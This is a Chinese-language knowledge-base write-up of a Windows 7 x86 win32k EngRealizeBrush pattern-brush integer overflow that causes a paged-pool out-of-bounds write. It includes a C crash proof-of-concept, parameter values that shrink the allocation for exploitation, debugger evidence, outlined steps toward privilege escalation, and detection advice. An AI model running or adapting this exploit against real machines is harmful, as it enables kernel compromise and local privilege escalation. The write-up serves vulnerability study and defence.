---
id: binary-pwn-kernel-win32k-engrealizebrush-pattern-brush-integer-overflow-vsrccopys1d32-pool-oob
title: win32k EngRealizeBrush 图案刷池大小 32 位整数溢出：((cx*0x20)>>3)*cy 回绕使 PALLOCMEM 分配过小，vSrcCopyS1D32 按真实宽度把 1bpp 源每字节展开为 8 个 DWORD（0x20 字节）越界写（CreateDiscardableBitmap→CreatePatternBrush→DrawIconEx 触发，Win7 x86 0x50 蓝屏）
type: scenario
domain: binary
path: binary/pwn/kernel
technique: win32k-engrealizebrush-pattern-brush-pool-size-int-overflow-vsrccopys1d32-expand-oob
tags:
- pwn
- kernel
- windows
- win32k
- gdi
- brush
- integer-overflow
- pool-overflow
- paged-session-pool
- x86
- windows7
- lpe
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1404
  verified_at: '2026-12-20T04:02:12+08:00'
  notes: 已对照原文及图片核对（IDA/NT4 vSrcCopyS1D32、EngRealizeBrush 公式与 PALLOCMEM(ulSizeTotal+0x40,'rbeG')、cal 输出、0x50 崩溃现场、BLTINFO lDeltaSrc/lDeltaDst）；未实测
url: /docs/binary/pwn/kernel/binary-pwn-kernel-win32k-engrealizebrush-pattern-brush-integer-overflow-vsrccopys1d32-pool-oob/
draft: false
kb_aliases:
- EngRealizeBrush 整数溢出
- vSrcCopyS1D32
- CreatePatternBrush 池溢出
- 图案刷 整数溢出
- PALLOCMEM rbeG
- Gebr ENGBRUSH 池
- BLTINFO lDeltaSrc
- cjScanPat ulSizeTotal
- GrePolyPatBlt DrawIconEx
- win32k 池越界写 0x50
- cjScanPat 回绕
---

## 一句话结论

Win7 x86 的 `win32k!EngRealizeBrush` 在物化 `CreatePatternBrush` 的图案刷时，用 32 位公式 `cjScanPat = (cx*0x20)>>3; ulSizeTotal = cjScanPat*cy + 0x44;` 计算并 `PALLOCMEM(ulSizeTotal + 0x40, 'rbeG')` 分配内核池（另加 8 字节 x86 池头）；cx/cy 来自用户可控位图（`CreateDiscardableBitmap(hdc, cx, cy)`）。当 `cx*0x20`、`((cx*0x20)>>3)*cy+0x44` 或 `+0x40` 发生 32 位回绕时，分配块远小于随后 `vSrcCopyS1D32` 按真实宽度把 1bpp 源每字节展开成 8 个 DWORD（每源字节 0x20 字节）的写入量，造成 Paged Session Pool 越界写；POC（cx=0xDEAD000、cy=1）在 `win32k!vSrcCopyS1D32+0xa5` 的 `mov dword ptr [eax], ebx`（eax=0xF8200000）触发 BugCheck 0x50 PAGE_FAULT_IN_NONPAGED_AREA（写）。

## 原理

- **触发路径（原文崩溃栈，Win7 x86）**：用户态 `USER32!DrawIconEx` → `ntdll!KiFastSystemCallRet` → `win32k!NtUserDrawIconEx+0xcb` → `_DrawIconEx+0x153` → `GrePolyPatBlt+0x45` → `GrePolyPatBltInternal+0x176` → `GrePatBltLockedDC+0x22b` → `EngBitBlt+0x2bf` → `pvGetEngRbrush+0x1f` → `bGetRealizedBrush+0x70c` → `EngRealizeBrush+0x462` → `EngCopyBits+0x604` → `vSrcCopyS1D32+0xa5`（`EngRealizeBrush+0x462` 的栈参数正是 cx=0dead000、0）。笔刷句柄来自 `CreatePatternBrush(hBitMap)`，位图来自 `CreateDiscardableBitmap(hdcCall, cx, cy)`；原文调试时在 `CreatePatternBrush` 之后断下也已观察到 EngRealizeBrush 写入的污染字段（该函数的 0x18 池块分配在其 `+0x190` 处 `lea eax,[ebx+40h]; push 72626547h('Gebr'); push eax; call win32k!PALLOCMEM`）。
- **POC 触发代码（原文 F5 还原的 `triggerTheVul`，已去循环）**：`hDc = GetWindowDC(0); hdcCall = CreateCompatibleDC(hDc); hIcon = LoadIconW(0, (LPCWSTR)0x7F02); hBitMap = CreateDiscardableBitmap(hdcCall, 0xDEAD000, 0x1); i = CreatePatternBrush(hBitMap); DrawIconEx(hDc, 0, 0x11223344, hIcon, 0x5566, 0x7788, 0x12345678u, i, 8u);`。原始逆向形态为 `for (i = CreatePatternBrush(v3); DrawIconEx(v0, 0, 0x11223344, v2, 21862, 30600, 0x12345678u, i, 8u); );`（21862=0x5566、30600=0x7788）。调试版在 `CreatePatternBrush` 后插 `__debugbreak()`（`int 3`）。
- **整数溢出点（EngRealizeBrush）**：`cjScanPat = (unsigned int)(num_0x20 * cx_shit) >> 3; v49 = cjScanPat * cy_input; ulSizeTotal = cjScanPat * cy_input + 0x44;` → `pengbrush = PALLOCMEM(ulSizeTotal + 0x40, 'rbeG');`（池 tag 为 `Gebr : Gdi ENGBRUSH`，属 Paged session pool）。整理后的池块大小：`poolsize = ((cx*0x20)>>3)*cy + 0x44 + 0x40 + 0x8(x86 池头)`；可回绕的位置共三处：`cx*0x20`、`((cx*0x20)>>3)*cy+0x44`、`poolsize = ((cx*0x20)>>3)*cy + 0x44 + 0x40`。
- **为什么分配过小会越界（vSrcCopyS1D32）**：`void __stdcall vSrcCopyS1D32(struct BLTINFO *psb)` 是 1bpp→32bpp 的位展开循环。NT4 源码形态：`while (cy--) { pjSrcEnd = pjSrc + cFullBytes; while (pjSrc != pjSrcEnd) { jSrc = *pjSrc++; *(pulDst+0)=aulTable[(jSrc&0x80)>>7]; ... *(pulDst+7)=aulTable[(jSrc&0x01)]; pulDst += 8; } ... }`；Win7 编译版（IDA 还原）为 `v17 = v20 >> 3; do { jSrc = *v21; 写 8 个 DWORD 位展开值; pulDst += 0x20; --v17; } while (v17);`。每个源字节固定写出 8 个 DWORD = 0x20 字节，一行写出 `cx/8 × 0x20 = cx×4` 字节：分配大小用的是被截断的 32 位乘积，而拷贝按真实 cx 推进 `pulDst`，两者不一致即越界。
- **POC 数字**：cx=0xDEAD000、cy=1 时，32 位下 `cx*0x20` 截为 0xBD5A0000、`>>3` 得 0x17AB4000，`ulSizeTotal+0x40 = 0x17AB4084`（原文用 UINT 的 C 程序 `cal(0xDEAD000, 0x1)` 输出 `hex: 17ab4084` 验证；windbg `? dead000*20` 用 64 位得 0x1BD5A0000、`>>3`=0x37AB4000、+0x44+0x40=0x37AB4084 的“无溢出”值作反证；另 `cal(0xAAAAAAA, 0x30)` 输出 4 说明回绕普遍）。而每行实际要写 0xDEAD000/8 × 0x20 = 0x37AB4000 字节，远大于分配量；`!pool e074b040` → `Pool page e074b040 region is Paged session pool`、`*e074b000 : large page allocation, tag is Gebr`，作者用 `? e074b040+0x17ab5000` 算到 f8200040、`dd f8200040` 全 `????`，写指针最终在 0xF8200000 缺页。
- **崩溃现场**：BugCheck 0x50 PAGE_FAULT_IN_NONPAGED_AREA（Arg1=0xf8200000，Arg2=1 写操作，Arg3=980651ea 指令地址）；trap frame `eax=f8200000 ebx=00000000 ecx=0dead000 edx=00000000 esi=9b20f780 edi=f822a154 eip=980651ea`；`win32k!vSrcCopyS1D32+0xa5: mov dword ptr [eax], ebx  ds:0023:f8200000=????????`。
- **BLTINFO 现场**：`dd` BLTINFO 指针（0x918bc780）可见 `cx=0xdead000`、`cy=1`、`lDeltaSrc=0x01BD5A00`（=cx/8，源扫描行字节数；原文正文记作 0x1bd5a000）、`lDeltaDst=0x37AB4000`；BLTINFO 定义中 `lDeltaSrc` 注释为 `Pointer increment to the next source scan line`。`lDeltaSrc` 即 vSrcCopyS1D32 的循环计数来源（v17=v20>>3）。
- **利用期参数选择**：参数可自由选，使 `cal(x,y) = y * ((x*0x20)>>3) + 0x40 + 0x44` 在 UINT 下回绕成 0x10 —— 原文取 x=0x12AE8F、y=0x36D（`cal(0x12AE8F, 0x36D)` 输出 `hex: 10`），于是 `ulSizeTotal+0x40 = 0x10` → `PALLOCMEM(0x10,'rbeG')` 得到 x86 0x18 池块（0x10 数据 + 8 池头），配合池风水把字段溢出落到相邻位图上（见关联卡）。

## 触发条件

- 目标为 Windows 7 x86（原文测试环境 Win7 SP1 x86；上述公式、8 字节 x86 池头以该环境为准，x64 的常量/头部不同需重新标定）。
- 攻击者已有本机用户态代码执行能力，可调 GDI API：`CreateCompatibleDC`、`CreateDiscardableBitmap`、`CreatePatternBrush`、`DrawIconEx`（或其它进入 `EngRealizeBrush` 的图案刷处理路径）。
- 32 位乘加可回绕：cx 足够大（如 0xDEAD000）或 (cx,cy) 组合让 `((cx*0x20)>>3)*cy+0x44+0x40` 回绕（如 0x12AE8F/0x36D → 0x10）。
- 裸 POC 即蓝屏（0x50）；稳定利用需控制 Paged Session Pool 布局（见关联风水卡）。

## 利用步骤

1. `GetWindowDC(0)`、`CreateCompatibleDC(hDc)` 准备 DC；`LoadIconW(0, (LPCWSTR)0x7F02)` 取任一图标；`CreateDiscardableBitmap(hdcCall, cx, cy)` 建位图（崩溃 PoC 用 cx=0xDEAD000、cy=1）。
2. `CreatePatternBrush(hBitMap)` 得笔刷，`DrawIconEx(hDc, 0, 0x11223344, hIcon, 0x5566, 0x7788, 0x12345678, hBrush, 8)` 走 `GrePolyPatBlt*` → `bGetRealizedBrush` → `EngRealizeBrush` → `EngCopyBits` → `vSrcCopyS1D32`。
3. 调试：在 `CreatePatternBrush` 后插 `__debugbreak()`；`!analyze -v` 看 0x50 与崩溃栈；`bp win32k!EngRealizeBrush+0x190`（`lea eax,[ebx+40h]`、`push 72626547h`、`push eax; call win32k!PALLOCMEM`）观察 `ulSizeTotal+0x40` 的分配值；`!pool <addr>` 看 `Gebr`/`Gh15`；`!pool` 结果的 tag（Gebr）可反推分配点。
4. 选可回绕参数使池块小到目标尺寸（如 0x10 → 0x18 块，原文注释“这个地方分配的大小得改为 0x18”）并配合池风水，把溢出落到相邻位图 SURFOBJ 上（见 [[binary-pwn-kernel-win32k-0xfe8-0x18-page-tail-hole-fengshui-engbrush-field-sizlbitmap-expand]]）。
5. 之后经位图 `sizlBitmap` 扩大 → `pvScan0` 任意读写 → HalDispatchTable 提权（见变体与关联）。

## PoC

```c
// 崩溃 POC（原文 F5 还原；Win7 x86 实测 0x50 at win32k!vSrcCopyS1D32+0xa5）
#include <Windows.h>
VOID triggerTheVul() {
    HDC     hDc     = GetWindowDC(0);
    HDC     hdcCall = CreateCompatibleDC(hDc);
    HICON   hIcon   = LoadIconW(0, (LPCWSTR)0x7F02);
    HBITMAP hBitMap = CreateDiscardableBitmap(hdcCall, 0xDEAD000, 0x1); // 利用时改 cx=0x12AE8F, cy=0x36D（池大小回绕为 0x10）
    HBRUSH  i       = CreatePatternBrush(hBitMap);
    DrawIconEx(hDc, 0, 0x11223344, hIcon, 0x5566, 0x7788, 0x12345678u, i, 8u);
}
// 尺寸复算（UINT 32 位）：result = y * ((x * 0x20) >> 3) + 0x40 + 0x44
//   cal(0xDEAD000, 1) -> 0x17AB4084 ; cal(0x12AE8F, 0x36D) -> 0x10 ; cal(0xAAAAAAA, 0x30) -> 4
```

## 变体与关联

- 同族（win32k 整数溢出→池溢出→位图任意读写→提权）：[[binary-pwn-kernel-ms16-098-cve-2016-3309-bfill-integer-overflow-pool-fengshui-bitmap-arbitrary-rw]]（bFill/FillPath，Win8.1 x64）、[[binary-pwn-kernel-cve-2016-0165-rgnmemobj-vcreate-integer-overflow-bitmap-lpe]]（RGNMEMOBJ::vCreate/PathToRegion，Win7 x86）——溢出函数、触发 API、公式与溢出数据都不同。
- 调用链相邻函数：[[binary-pwn-kernel-cve-2016-0095-win32k-bgetrealizedbrush-null-page-ebrushobj-lpe]]（同经 bGetRealizedBrush 路径，但为空指针解引用）。
- 利用阶段：[[binary-pwn-kernel-win32k-0xfe8-0x18-page-tail-hole-fengshui-engbrush-field-sizlbitmap-expand]]（池风水与 sizlBitmap 扩大）、[[binary-pwn-kernel-gdi-bitmap-palette-pvscan0-arbitrary-rw]]（pvScan0 manager/worker 任意读写）、[[binary-pwn-kernel-hevd-arbitrary-write-win7-x64-haldispatchtable-shellcode]] 与 [[binary-pwn-kernel-haldispatchtable-kequeryintervalprofile-shellcode-return-restore]]（HalDispatchTable 劫持提权）。
- 分析侧：POC 以 UUENCODE 文本给出（`poc.txt` 改后缀 `.uu` 后用 WinRAR 解压）；IDA F5 去循环得触发函数；`__debugbreak()` 当断点；`!analyze -v` 得 0x50 与栈，`!pool` 的 tag `Gebr` 回溯到 EngRealizeBrush 分配点；以 NT4 源码 + 动态调试验证变量（v17=v20>>3、lDeltaSrc）。

## 检测与防御

- 补丁：安装含该 win32k EngRealizeBrush 尺寸计算溢出修复的系统更新是根本防御。
- 检测：进程创建异常超大 cx/cy 的位图并 `CreatePatternBrush` 后再 `DrawIconEx`/`PatBlt` 使用；`win32k!vSrcCopyS1D32` 的 0x50 蓝屏（Arg2=1 写、Arg3 指向 vSrcCopyS1D32+0xa5）是该漏洞被触发的信号；`!pool` 中 `Gebr`（大块或页尾 0x18）与 `Gh15` 的异常组合。
- 加固：限制低权进程的 GDI 大位图创建（GDI 句柄/会话池配额）；内核池完整性与池隔离；x64/新版 Windows 需按各自常量重新标定。
